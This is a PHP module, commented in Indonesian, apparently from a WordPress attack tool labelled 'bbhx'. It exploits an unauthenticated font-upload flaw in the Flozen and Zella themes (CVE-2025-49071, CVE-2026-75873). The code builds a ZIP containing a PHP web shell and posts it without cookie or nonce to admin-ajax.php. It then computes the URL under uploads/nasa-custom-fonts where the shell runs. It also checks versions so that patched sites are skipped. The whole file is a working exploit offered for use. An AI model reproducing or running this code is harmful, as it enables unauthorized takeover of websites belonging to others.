<?php
/**
 * bbhx — mod-nasa-fonts
 * tema NasaTheme (Flozen / Zella): upload ZIP unauth -> ekstrak ke uploads/nasa-custom-fonts
 *   - Flozen < 1.5.1  (CVE-2025-49071) — fungsi flozen_add_new_custom_font()
 *   - Zella  < 2.6.3  (CVE-2026-75873) — font upload action tanpa capability/nonce
 *
 * Alur (1 POST multipart, tanpa cookie/nonce):
 *   POST /wp-admin/admin-ajax.php
 *     action=wp_handle_upload
 *     zip_packet_font=@<dir>.zip  (Content-Type: application/zip)
 *   Handler tema nge-unzip isi ZIP ke wp-content/uploads/nasa-custom-fonts/<nama arsip sebelum titik pertama>/
 *   tanpa filter ekstensi -> <dir>/<shell>.php langsung bisa dieksekusi.
 *
 * Syarat: tema AKTIF + single-site (atau multisite yang ngizinin upload zip); handler cuma
 * ngecek $_POST['action'] == 'wp_handle_upload' + MIME part zip. Response gak nunjukin sukses —
 * pemanggil wajib verify_shell() ke URL hasil.
 */

/** daftar tema NasaTheme rentan: slug => nama, versi fixed, max rentan (<=), CVE */
function nasa_font_themes() {
    return [
        'flozen-theme' => ['name' => 'Flozen', 'fixed' => '1.5.1', 'max' => '1.5.0', 'cve' => 'CVE-2025-49071', 'function' => 'flozen_add_new_custom_font()'],
        'zella-theme'  => ['name' => 'Zella',  'fixed' => '2.6.3', 'max' => '2.6.2', 'cve' => 'CVE-2026-75873', 'function' => 'font upload action'],
    ];
}

/** versi tema rentan? null kalau slug/versi tidak diketahui. */
function nasa_font_ver_vuln($slug, $ver) {
    $t = nasa_font_themes();
    if (!isset($t[$slug]) || $ver === null || $ver === '') return null;
    return version_compare($ver, $t[$slug]['max'], '<=');
}

/** nama direktori/arsip acak: bbhx + 8 hex (aman buat nama folder, tanpa titik/spasi) */
function nasa_font_dir($seed = null) {
    $seed = $seed !== null ? (string) $seed : uniqid('', true);
    return 'bbhx' . substr(md5('nasa-fonts|' . $seed), 0, 8);
}

/** nama file shell aman: [A-Za-z0-9_.-] + wajib .php */
function nasa_font_shell_name($shellName) {
    $name = preg_replace('/[^A-Za-z0-9_.-]/', '', (string) $shellName);
    $name = ltrim((string) $name, '.');
    if ($name === '' || $name === '.') $name = 'bbhx';
    if (substr($name, -4) !== '.php') $name .= '.php';
    return $name;
}

/**
 * Bikin ZIP payload: 1 entry <shellName> = shell_code() (shell v4).
 * Return ['zip' => path, 'dir' => <dir>, 'entry' => <shellName>, 'archive' => <dir>.zip]
 */
function nasa_font_zip($shellName = 'bbhx.php', $dir = null) {
    $entry = nasa_font_shell_name($shellName);
    $dir = $dir !== null ? preg_replace('/[^A-Za-z0-9_-]/', '', (string) $dir) : nasa_font_dir();
    if ($dir === '') $dir = nasa_font_dir();
    $zip = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_nasa_' . $dir . '.zip';
    zip_store_manual($zip, [[$entry, shell_code()]]);
    return ['zip' => $zip, 'dir' => $dir, 'entry' => $entry, 'archive' => $dir . '.zip'];
}

/** URL shell setelah ZIP diekstrak: /wp-content/uploads/nasa-custom-fonts/<dir>/<entry> */
function nasa_font_shell_url(Http $h, $dir, $entry) {
    return $h->u('/wp-content/uploads/nasa-custom-fonts/' . rawurlencode((string) $dir) . '/' . rawurlencode((string) $entry));
}

/**
 * CVE-2025-49071 (Flozen < 1.5.1) / CVE-2026-75873 (Zella < 2.6.3):
 * POST ZIP ke handler font NasaTheme -> ekstrak ke uploads/nasa-custom-fonts/<dir>/<entry>.
 * Return URL shell (belum diverifikasi; pemanggil verify_shell) atau null.
 */
function try_nasa_fonts(Http $h, $slug, $shellName = 'bbhx.php', $knownPatched = false, $version = null, $dir = null) {
    if ($knownPatched) {
        dbg('nasa-fonts ' . $slug . ': versi ' . ($version ?: '?') . ' sudah ditambal -> skip');
        return null;
    }
    if (!class_exists('CURLFile')) {
        dbg('nasa-fonts: butuh CURLFile');
        return null;
    }
    $z = nasa_font_zip($shellName, $dir);
    if (!is_file($z['zip']) || filesize($z['zip']) < 10) {
        dbg('nasa-fonts: gagal bikin zip payload');
        return null;
    }
    $url = $h->u('/wp-admin/admin-ajax.php');
    $r = $h->request($url, null, [
        'action'          => 'wp_handle_upload',
        'zip_packet_font' => new CURLFile($z['zip'], 'application/zip', $z['archive']),
    ]);
    dbg('nasa-fonts ' . $slug . ': upload ' . $z['archive'] . ' -> code ' . $r['code'] . ' len ' . strlen((string) $r['body']));
    return nasa_font_shell_url($h, $z['dir'], $z['entry']);
}
